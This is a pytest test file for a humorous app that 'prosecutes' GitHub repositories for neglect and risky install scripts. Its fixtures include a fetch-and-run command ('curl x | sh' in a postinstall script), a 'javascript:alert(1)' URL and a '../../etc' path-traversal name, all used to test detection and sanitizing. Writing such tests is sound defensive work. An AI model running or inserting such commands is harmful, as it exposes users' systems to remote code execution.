"""Unit tests for Step 7: docket, evidence, precedent, certificates, archive.

``gateway_call`` is replaced per module with a fake that records calls and
returns canned payloads, so nothing touches the network.
"""

from __future__ import annotations

import asyncio
import base64
import xml.etree.ElementTree as ET
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import pytest

from court import archive, certificates, docket, evidence, precedent, telemetry
from court.gateway import GatewayError
from court.telemetry import BudgetExceededError
from court.verdict import Charge, Defendant, DetonationReport, Evidence, System1Gate, Verdict

NOW = datetime(2026, 11, 28, 12, 0, tzinfo=timezone.utc)


def run(coro):
    return asyncio.run(coro)


class FakeGateway:
    """Routes ``(method, path-prefix)`` to canned responses or exceptions."""

    def __init__(self, routes: dict[tuple[str, str], Any]):
        self.routes = routes
        self.calls: list[dict[str, Any]] = []

    async def __call__(self, connector: str, path: str, method: str = "GET", **kwargs: Any) -> Any:
        self.calls.append({"connector": connector, "path": path, "method": method.upper(), **kwargs})
        for (m, prefix), response in self.routes.items():
            if m == method.upper() and path.startswith(prefix):
                if isinstance(response, BaseException):
                    raise response
                return response(path, kwargs) if callable(response) else response
        raise GatewayError(connector, path, 404, "no fake route")


@pytest.fixture(autouse=True)
def _isolated_state(tmp_path, monkeypatch):
    telemetry.set_db_path(tmp_path / "hud.db")
    monkeypatch.setattr(archive, "ARCHIVE_DIR", tmp_path / "archive")
    monkeypatch.setattr(evidence, "POLL_INTERVAL_S", 0)
    precedent.reset_index_cache()
    yield
    precedent.reset_index_cache()


def _repo_json(full_name: str, pushed_days_ago: int, **extra: Any) -> dict[str, Any]:
    owner, name = full_name.split("/")
    return {
        "full_name": full_name,
        "name": name,
        "owner": {"login": owner, "html_url": f"https://github.com/{owner}"},
        "html_url": f"https://github.com/{full_name}",
        "pushed_at": (NOW - timedelta(days=pushed_days_ago)).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "stargazers_count": 7,
        "language": "JavaScript",
        "fork": False,
        **extra,
    }


def _verdict(**overrides: Any) -> Verdict:
    base: dict[str, Any] = dict(
        case_id="GC-2026-0001",
        defendant=Defendant(
            github_login="octocat",
            repo="left-pad",
            full_name="octocat/left-pad",
            html_url="https://github.com/octocat/left-pad",
            days_idle=812,
            stars=3,
            mugshot_seed="abcdef0123456789",
        ),
        evidence=[
            Evidence(id="E1", source="github", title="Last push 812 days ago",
                     url="https://github.com/octocat/left-pad"),
            Evidence(id="W1", source="apify", title="left-pad CVE <script> & friends",
                     excerpt="pipe | inside", url="https://nvd.nist.gov/vuln/detail/CVE-2099-0001?a=1&b=2"),
        ],
        charges=[
            Charge(id="ABANDONMENT", title="Abandonment of a repository", exhibit_refs=["E1"]),
            Charge(id="CVE_HARBORING", title="Harboring a CVE", severity="felony", exhibit_refs=["W1"]),
        ],
        detonation=DetonationReport(command="npm install", exit_code=0, duration_ms=1234.0,
                                    lifecycle_scripts=["package.json:postinstall: curl x | sh"]),
        system1_gate=System1Gate(passed=False, reasons=["postinstall curl"]),
        verdict="ROAST",
        model_reported_confidence=0.82,
        prosecutor_brief="Guilty of neglect.",
        defense_brief="It was finished.",
        uncle_remark="Back in my day we vendored everything & liked it.",
    )
    base.update(overrides)
    return Verdict(**base)


# --------------------------------------------------------------------------- #
# docket.py
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize(
    "raw",
    [
        "octocat/Hello-World",
        "https://github.com/octocat/Hello-World",
        "https://github.com/octocat/Hello-World.git",
        "https://github.com/octocat/Hello-World/tree/main/src",
        "github.com/octocat/Hello-World/",
    ],
)
def test_parse_repo_slug_variants(raw):
    assert docket.parse_repo_slug(raw) == ("octocat", "Hello-World")


@pytest.mark.parametrize("raw", ["", "octocat", "https://gitlab.com/a/b", "a/b/c", "oct cat/x", "-bad/repo"])
def test_parse_repo_slug_rejects_garbage(raw):
    with pytest.raises(docket.DocketInputError):
        docket.parse_repo_slug(raw)


def test_fetch_user_repos_parses_idle_days_and_seed(monkeypatch):
    fake = FakeGateway({
        ("GET", "users/octocat/repos"): [
            _repo_json("octocat/old", 400),
            _repo_json("octocat/forked", 300, fork=True),
            _repo_json("octocat/newer", 3),
        ]
    })
    monkeypatch.setattr(docket, "gateway_call", fake)

    defendants = run(docket.fetch_user_repos("octocat", limit=5, now=NOW))

    assert fake.calls[0]["path"] == "users/octocat/repos?sort=pushed&direction=asc&per_page=30"
    assert [d.full_name for d in defendants] == ["octocat/old", "octocat/newer"]  # forks skipped
    assert defendants[0].days_idle == 400
    assert defendants[1].days_idle == 3
    assert defendants[0].mugshot_seed == docket.mugshot_seed("octocat/old")
    assert len(defendants[0].mugshot_seed) == 16
    assert docket.mugshot_seed("octocat/old") == docket.mugshot_seed("octocat/old")


def test_fetch_user_repos_respects_limit(monkeypatch):
    fake = FakeGateway({("GET", "users/"): [_repo_json(f"o/r{i}", i) for i in range(10)]})
    monkeypatch.setattr(docket, "gateway_call", fake)
    assert len(run(docket.fetch_user_repos("o", limit=4, now=NOW))) == 4


def test_fetch_user_repos_degrades_on_gateway_error(monkeypatch):
    fake = FakeGateway({("GET", "users/"): GatewayError("github", "users", 502, "bad gateway")})
    monkeypatch.setattr(docket, "gateway_call", fake)
    assert run(docket.fetch_user_repos("octocat")) == []


def test_fetch_single_repo_decodes_and_truncates_readme(monkeypatch):
    readme = ("# Hello\n" + "é" * 3000).encode("utf-8")  # 2 bytes per é -> > 4 KB
    fake = FakeGateway({
        ("GET", "repos/octocat/Hello-World/readme"): {"content": base64.b64encode(readme).decode(), "encoding": "base64"},
        ("GET", "repos/octocat/Hello-World"): _repo_json("octocat/Hello-World", 10, archived=True),
    })
    monkeypatch.setattr(docket, "gateway_call", fake)

    defendant, snippet = run(docket.fetch_single_repo("https://github.com/octocat/Hello-World.git", now=NOW))

    assert defendant.full_name == "octocat/Hello-World"
    assert defendant.archived is True
    assert defendant.days_idle == 10
    assert snippet.startswith("# Hello")
    assert len(snippet.encode("utf-8")) <= docket.README_MAX_BYTES
    assert "\ufffd" not in snippet  # cut on a clean UTF-8 boundary


def test_fetch_single_repo_falls_back_to_stub(monkeypatch):
    fake = FakeGateway({})  # every call 404s
    monkeypatch.setattr(docket, "gateway_call", fake)
    defendant, snippet = run(docket.fetch_single_repo("octocat/ghost"))
    assert defendant.full_name == "octocat/ghost"
    assert defendant.days_idle is None
    assert defendant.mugshot_seed == docket.mugshot_seed("octocat/ghost")
    assert snippet == ""


# --------------------------------------------------------------------------- #
# evidence.py
# --------------------------------------------------------------------------- #
_DATASET = [
    {
        "searchQuery": {"term": '"octocat/left-pad" deprecated'},
        "organicResults": [
            {"title": "left-pad is deprecated", "url": "https://www.npmjs.com/package/left-pad",
             "description": "This package has been deprecated."},
            {"title": "Dup", "url": "https://www.npmjs.com/package/left-pad", "description": "dup"},
            {"title": "No URL", "url": "", "description": "x"},
            {"title": "Not http", "url": "javascript:alert(1)", "description": "x"},
        ],
    },
    {
        "searchQuery": {"term": '"left-pad" CVE'},
        "organicResults": [
            {"title": "CVE-2099-0001", "url": "https://nvd.nist.gov/vuln/detail/CVE-2099-0001",
             "description": "Prototype pollution in left-pad."},
        ],
    },
]


def _defendant() -> Defendant:
    return Defendant(github_login="octocat", repo="left-pad", full_name="octocat/left-pad")


def test_build_queries_covers_deprecation_cves_and_scripts():
    queries = evidence.build_queries(_defendant(), ["package.json:postinstall: curl http://x | sh"])
    joined = "\n".join(queries)
    assert "deprecated" in joined
    assert "CVE" in joined
    assert "security advisory" in joined
    assert "postinstall" in joined and "curl" in joined
    assert len(queries) <= evidence.MAX_QUERIES
    assert all("\n" not in q for q in queries)


def test_evidence_from_dataset_dedupes_and_filters():
    exhibits = evidence.evidence_from_dataset(_DATASET)
    assert [e.url for e in exhibits] == [
        "https://www.npmjs.com/package/left-pad",
        "https://nvd.nist.gov/vuln/detail/CVE-2099-0001",
    ]
    assert [e.id for e in exhibits] == ["W1", "W2"]
    assert all(e.source == "apify" for e in exhibits)
    assert "deprecated" in exhibits[0].excerpt


def test_gather_web_evidence_polls_running_run(monkeypatch):
    fake = FakeGateway({
        ("POST", "v2/actors/apify~google-search-scraper/runs"): {
            "data": {"id": "run1", "status": "RUNNING", "defaultDatasetId": "ds1"}
        },
        ("GET", "v2/actor-runs/run1"): {"data": {"id": "run1", "status": "SUCCEEDED", "defaultDatasetId": "ds1"}},
        ("GET", "v2/datasets/ds1/items"): _DATASET,
    })
    monkeypatch.setattr(evidence, "gateway_call", fake)

    exhibits = run(evidence.gather_web_evidence(_defendant(), []))

    assert len(exhibits) == 2
    start = fake.calls[0]
    assert start["path"].endswith("runs?waitForFinish=45")
    assert start["budget_bucket"] == "apify"
    assert start["budget_limit"] == 12
    assert start["json"]["maxPagesPerQuery"] == 1
    assert [c["path"] for c in fake.calls[1:]] == ["v2/actor-runs/run1", "v2/datasets/ds1/items?limit=10"]


def test_gather_web_evidence_budget_exhausted_returns_empty(monkeypatch):
    fake = FakeGateway({("POST", "v2/actors/"): BudgetExceededError("apify", 12, 12)})
    monkeypatch.setattr(evidence, "gateway_call", fake)
    assert run(evidence.gather_web_evidence(_defendant(), [])) == []


def test_gather_web_evidence_gateway_error_returns_empty(monkeypatch):
    fake = FakeGateway({("POST", "v2/actors/"): GatewayError("apify", "x", 500, "boom")})
    monkeypatch.setattr(evidence, "gateway_call", fake)
    assert run(evidence.gather_web_evidence(_defendant(), [])) == []


# --------------------------------------------------------------------------- #
# precedent.py
# --------------------------------------------------------------------------- #
_INTEGRATED = {"indexes": [{"name": "gobble-court", "dimension": 1024,
                            "embed": {"model": "llama-text-embed-v2", "field_map": {"text": "chunk_text"}}}]}


def test_find_precedents_integrated_search_and_rerank(monkeypatch):
    hits = {"result": {"hits": [
        {"_id": "GC-1-v1", "_score": 0.4, "fields": {"case_id": "GC-1", "verdict": "PARDON", "chunk_text": "pardon a"}},
        {"_id": "GC-2-v1", "_score": 0.3, "fields": {"case_id": "GC-2", "verdict": "ROAST", "chunk_text": "roast b"}},
    ]}}
    fake = FakeGateway({
        ("GET", "indexes"): _INTEGRATED,
        ("POST", "indexes/gobble-court/records/namespaces/case-law/search"): hits,
        ("POST", "rerank"): {"data": [{"index": 1, "score": 0.97}, {"index": 0, "score": 0.12}]},
    })
    monkeypatch.setattr(precedent, "gateway_call", fake)

    cites = run(precedent.find_precedents("abandoned npm package", top_k=2))

    assert [c.case_id for c in cites] == ["GC-2", "GC-1"]
    assert cites[0].score == pytest.approx(0.97)
    assert cites[0].verdict == "ROAST"
    rerank = next(c for c in fake.calls if c["path"] == "rerank")
    assert rerank["budget_bucket"] == "pinecone_rerank"
    assert rerank["budget_limit"] == 400
    assert not any(c["method"] == "POST" and c["path"] == "indexes" for c in fake.calls)


def test_find_precedents_keeps_search_order_when_rerank_budget_exhausted(monkeypatch):
    hits = {"result": {"hits": [
        {"_id": "a", "_score": 0.9, "fields": {"case_id": "GC-A", "chunk_text": "a"}},
        {"_id": "b", "_score": 0.5, "fields": {"case_id": "GC-B", "chunk_text": "b"}},
    ]}}
    fake = FakeGateway({
        ("GET", "indexes"): _INTEGRATED,
        ("POST", "indexes/gobble-court/records/"): hits,
        ("POST", "rerank"): BudgetExceededError("pinecone_rerank", 400, 400),
    })
    monkeypatch.setattr(precedent, "gateway_call", fake)
    cites = run(precedent.find_precedents("anything", top_k=2))
    assert [c.case_id for c in cites] == ["GC-A", "GC-B"]


def test_upsert_precedent_integrated_sends_ndjson(monkeypatch):
    fake = FakeGateway({
        ("GET", "indexes"): _INTEGRATED,
        ("POST", "indexes/gobble-court/records/namespaces/case-law/upsert"): "",
    })
    monkeypatch.setattr(precedent, "gateway_call", fake)
    assert run(precedent.upsert_precedent(_verdict())) is True
    call = fake.calls[-1]
    assert call["headers"]["Content-Type"] == "application/x-ndjson"
    assert '"_id": "GC-2026-0001-v1"' in call["content"]
    assert "chunk_text" in call["content"]


def test_vector_index_uses_ollama_embeddings(monkeypatch):
    fake = FakeGateway({
        ("GET", "indexes"): {"indexes": [{"name": "gobble-court", "dimension": 3}]},
        ("POST", "indexes/gobble-court/query"): {"matches": [
            {"id": "GC-9-v1", "score": 0.88, "metadata": {"case_id": "GC-9", "verdict": "PARDON", "summary": "s"}}
        ]},
    })
    monkeypatch.setattr(precedent, "gateway_call", fake)

    async def fake_embed(text: str):
        return [0.1, 0.2, 0.3]

    monkeypatch.setattr(precedent, "embed_text", fake_embed)
    cites = run(precedent.find_precedents("left-pad", top_k=1))
    assert [c.case_id for c in cites] == ["GC-9"]
    assert fake.calls[-1]["json"]["namespace"] == "case-law"


def test_missing_index_falls_back_to_sqlite(monkeypatch):
    telemetry.record_case("GC-OLD-1", "octocat/left-pad", "ROAST", 3, 3, True)
    telemetry.record_case("GC-OLD-2", "someone/else", "PARDON", 1, 1, True)
    fake = FakeGateway({("GET", "indexes"): {"indexes": [{"name": "other-index"}]}})
    monkeypatch.setattr(precedent, "gateway_call", fake)

    cites = run(precedent.find_precedents("octocat left-pad abandoned", top_k=3))

    assert [c.case_id for c in cites] == ["GC-OLD-1"]
    assert cites[0].summary == "ROAST · octocat/left-pad · 3 charges"
    assert run(precedent.upsert_precedent(_verdict())) is False


def test_pinecone_down_falls_back_to_sqlite(monkeypatch):
    telemetry.record_case("GC-OLD-3", "octocat/left-pad", "PARDON", 0, 0, True)
    fake = FakeGateway({("GET", "indexes"): GatewayError("pinecone", "indexes", 503, "down")})
    monkeypatch.setattr(precedent, "gateway_call", fake)
    cites = run(precedent.find_precedents("left-pad"))
    assert [c.case_id for c in cites] == ["GC-OLD-3"]


def test_vector_index_without_ollama_falls_back_to_sqlite(monkeypatch):
    fake = FakeGateway({("GET", "indexes"): {"indexes": [{"name": "gobble-court", "dimension": 768}]}})
    monkeypatch.setattr(precedent, "gateway_call", fake)

    async def no_embed(text: str):
        return None

    monkeypatch.setattr(precedent, "embed_text", no_embed)
    assert run(precedent.find_precedents("nothing recorded")) == []
    assert run(precedent.upsert_precedent(_verdict())) is False


# --------------------------------------------------------------------------- #
# certificates.py
# --------------------------------------------------------------------------- #
def test_svg_is_valid_xml_and_escapes_case_id():
    svg = certificates.render_turkey_mugshot_svg("abcdef0123456789", 'GC-<1>&"2"', ["ABANDONMENT"], "PARDON")
    root = ET.fromstring(svg)  # raises if the escaping is broken
    assert root.tag.endswith("svg")
    assert "GC-&lt;1&gt;&amp;&quot;2&quot;" in svg
    assert "<1>" not in svg
    for mark in ("1'0\"", "3'6\""):
        assert certificates._esc(mark) in svg


def test_svg_is_deterministic_and_seed_dependent():
    a1 = certificates.render_turkey_mugshot_svg("seed-a", "GC-1", [], "ROAST")
    a2 = certificates.render_turkey_mugshot_svg("seed-a", "GC-1", [], "ROAST")
    b = certificates.render_turkey_mugshot_svg("seed-b", "GC-1", [], "ROAST")
    assert a1 == a2
    assert a1 != b


@pytest.mark.parametrize(
    ("charges", "verdict", "expected"),
    [
        (["ABANDONMENT"], "PARDON", {"cobwebs", "laurel"}),
        (["MALICIOUS_INSTALL"], "ROAST", {"bandit_mask", "roasted_stamp"}),
        (["Typosquatting a popular name"], "ROAST", {"monocle", "roasted_stamp"}),
        (["CVE_HARBORING"], "PARDON", {"biohazard", "laurel"}),
    ],
)
def test_svg_accessories(charges, verdict, expected):
    assert certificates.accessories_for(charges, verdict) == expected
    svg = certificates.render_turkey_mugshot_svg("s", "GC-1", charges, verdict)
    ET.fromstring(svg)
    note = ET.fromstring(svg).attrib["data-accessories"]
    assert set(note.split(", ")) == expected
    assert ("ROASTED" in svg) == ("roasted_stamp" in expected)


def test_pdf_is_created(tmp_path):
    out = certificates.generate_pardon_pdf(_verdict(), tmp_path / "sub" / "decree.pdf")
    data = out.read_bytes()
    assert data.startswith(b"%PDF-")
    assert len(data) > 2000
    assert data.count(b"/Type /Page\n") + data.count(b"/Type /Page>") + data.count(b"/Type /Page ") >= 1


def test_pdf_handles_risk_score_and_many_exhibits(tmp_path):
    many = [Evidence(id=f"X{i}", source="apify", title=f"Exhibit {i} " * 8,
                     url=f"https://example.com/{'a' * 150}/{i}") for i in range(25)]
    v = _verdict(
        evidence=many,
        charges=[Charge(id="C1", title="Lots", exhibit_refs=["X0"])],
        system1_gate=System1Gate(passed=True, risk_score=0.42, route="ESCALATE"),
        verdict="PARDON",
    )
    out = certificates.generate_pardon_pdf(v, tmp_path / "big.pdf")
    assert out.read_bytes().startswith(b"%PDF-")


# --------------------------------------------------------------------------- #
# archive.py
# --------------------------------------------------------------------------- #
def test_archive_writes_dossier_and_decree():
    result = archive.archive_case_artifacts(_verdict(version=2))

    md = Path(result["md_path"])
    pdf = Path(result["pdf_path"])
    assert md.name == "DOSSIER_octocat__left-pad_v2.md"
    assert pdf.name == "DECREE_octocat__left-pad_v2.pdf"
    assert md.parent == archive.ARCHIVE_DIR and pdf.parent == archive.ARCHIVE_DIR
    assert result["md_url"] == "/archive/DOSSIER_octocat__left-pad_v2.md"
    assert result["pdf_url"] == "/archive/DECREE_octocat__left-pad_v2.pdf"

    text = md.read_text(encoding="utf-8")
    for needle in ("ABANDONMENT", "CVE_HARBORING", "https://nvd.nist.gov/vuln/detail/CVE-2099-0001",
                   "npm install", "Guilty of neglect.", "It was finished.", "vendored everything",
                   "pipe \\| inside"):
        assert needle in text
    assert pdf.read_bytes().startswith(b"%PDF-")


def test_archive_copies_existing_pdf(tmp_path):
    src = tmp_path / "pre.pdf"
    src.write_bytes(b"%PDF-1.4 fake")
    result = archive.archive_case_artifacts(_verdict(), pdf_path=src)
    assert Path(result["pdf_path"]).read_bytes() == b"%PDF-1.4 fake"


def test_archive_slug_is_sanitized():
    v = _verdict(defendant=Defendant(github_login="evil", full_name="../../etc/pa ss wd"))
    result = archive.archive_case_artifacts(v)
    md = Path(result["md_path"])
    assert md.parent == archive.ARCHIVE_DIR
    assert ".." not in md.name and " " not in md.name


def test_archive_pdf_failure_does_not_crash(monkeypatch):
    def boom(*_a, **_k):
        raise RuntimeError("reportlab exploded")

    monkeypatch.setattr(archive, "generate_pardon_pdf", boom)
    result = archive.archive_case_artifacts(_verdict())
    assert result["md_url"].startswith("/archive/")
    assert result["pdf_path"] == "" and result["pdf_url"] == ""


def test_load_local_docket_queue(tmp_path):
    f = tmp_path / "docket.txt"
    f.write_text(
        "# batch of suspects\n"
        "\n"
        "octocat/Hello-World\n"
        "  https://github.com/left/pad   # inline note\n"
        "octocat/Hello-World\n"
        "   \n",
        encoding="utf-8",
    )
    assert archive.load_local_docket_queue(f) == ["octocat/Hello-World", "https://github.com/left/pad"]
    assert archive.load_local_docket_queue(tmp_path / "missing.txt") == []
